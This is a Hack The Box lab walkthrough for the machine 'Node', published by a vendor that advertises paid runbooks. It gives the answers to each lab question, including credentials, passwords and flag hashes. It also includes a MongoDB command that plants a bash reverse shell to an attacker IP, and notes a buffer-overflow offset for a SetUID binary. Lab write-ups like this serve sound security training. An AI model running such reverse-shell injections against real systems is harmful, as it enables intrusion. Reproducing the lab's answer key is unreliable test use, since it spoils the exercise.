# ⚡ SecLabs Playbook: Node

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Linux-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Medium-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Node** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Node` |
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Tier** | Medium |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

> **Assessment Query / Target Milestone:** How many TCP ports are listening on Node?

* **Observed Evidence / Output:** 2

![step_01.png](./images/step_01.png)

> **Assessment Query / Target Milestone:** What is the relative path on the TCP port 3000 webserver that returns JSON data about the latest users on the system?

* **Observed Evidence / Output:** /api/users/latest

![step_02.png](./images/step_02.png)

> **Assessment Query / Target Milestone:** What is the username of the administrator user that isn't includes in the latest users?

* **Observed Evidence / Output:** myP14ceAdm1nAcc0uNT

![step_03.png](./images/step_03.png)

> **Assessment Query / Target Milestone:** What is the myP14ceAdm1nAcc0uNT user's password on the site?

* **Observed Evidence / Output:** manchester

![step_04.png](./images/step_04.png)

> **Assessment Query / Target Milestone:** What is the name of the file that comes from the "Download Backup" button?

* **Observed Evidence / Output:** myplace.backup

![step_05.png](./images/step_05.png)

> **Assessment Query / Target Milestone:** What is the password for the Zip archive?

* **Observed Evidence / Output:** magicword

![step_06.png](./images/step_06.png)

![step_07.png](./images/step_07.png)

![step_08.png](./images/step_08.png)

![step_09.png](./images/step_09.png)

> **Assessment Query / Target Milestone:** What is the database password for the mark user?

* **Observed Evidence / Output:** 5AYRft73VtFpc84k

![step_10.png](./images/step_10.png)

![step_11.png](./images/step_11.png)

> **Assessment Query / Target Milestone:** What is the full path to the JS file being run as tom (besides the web application)?

* **Observed Evidence / Output:** /var/scheduler/app.js

![step_12.png](./images/step_12.png)

> **Assessment Query / Target Milestone:** What collection is the scheduler application reading from MongoDB?

* **Observed Evidence / Output:** tasks

![step_13.png](./images/step_13.png)

**Submit the flag located in the tom user's home directory.**

* **Observed Evidence / Output:** 988c0c92eb2426c713557c07d718183e

```jsx
mongo -u mark -p 5AYRft73VtFpc84k --authenticationDatabase scheduler
use scheduler
db.tasks.insertOne({ cmd: "bash -i >& /dev/tcp/10.10.14.8/9001 0>&1" })

```

![step_14.png](./images/step_14.png)

![step_15.png](./images/step_15.png)

> **Assessment Query / Target Milestone:** What is the full path to the SetUID binary owned by root that's called from the web application?

* **Observed Evidence / Output:** /usr/local/bin/backup

![step_16.png](./images/step_16.png)

> **Assessment Query / Target Milestone:** How many arguments are passed to `backup` to get it to run?

* **Observed Evidence / Output:** 3

![step_17.png](./images/step_17.png)

> **Assessment Query / Target Milestone:** What is the full path of the file that contains valid "magic words" to allow running `backup`?

* **Observed Evidence / Output:** /etc/myspace/keys

![step_18.png](./images/step_18.png)

**If the arguments passed in are 1, 2, and 3, which number is the magic word passed in?**

* **Observed Evidence / Output:** 2

![step_19.png](./images/step_19.png)

> **Assessment Query / Target Milestone:** Which argument can trigger a buffer overflow vulnerability in the binary?

* **Observed Evidence / Output:** 3

> **Assessment Query / Target Milestone:** What is the offset from the start of the data in argument three until where it overwrites EIP.

* **Observed Evidence / Output:** 512

**Submit the flag located in the root user's home directory.**

* **Observed Evidence / Output:** a9b95b1f5dde26a7e2b79684a23db467

![step_20.png](./images/step_20.png)

![step_21.png](./images/step_21.png)

![step_22.png](./images/step_22.png)

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Audit listening sockets via `ss -tulpn`, apply UFW / iptables rules, and patch daemon binaries. | `nmap -p- --open -T4 $TARGET_IP` |
| **Local Privilege Escalation** | Apply OS kernel security updates and implement centralized secret management. | `uname -r && apt-get -s upgrade | grep -i security` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
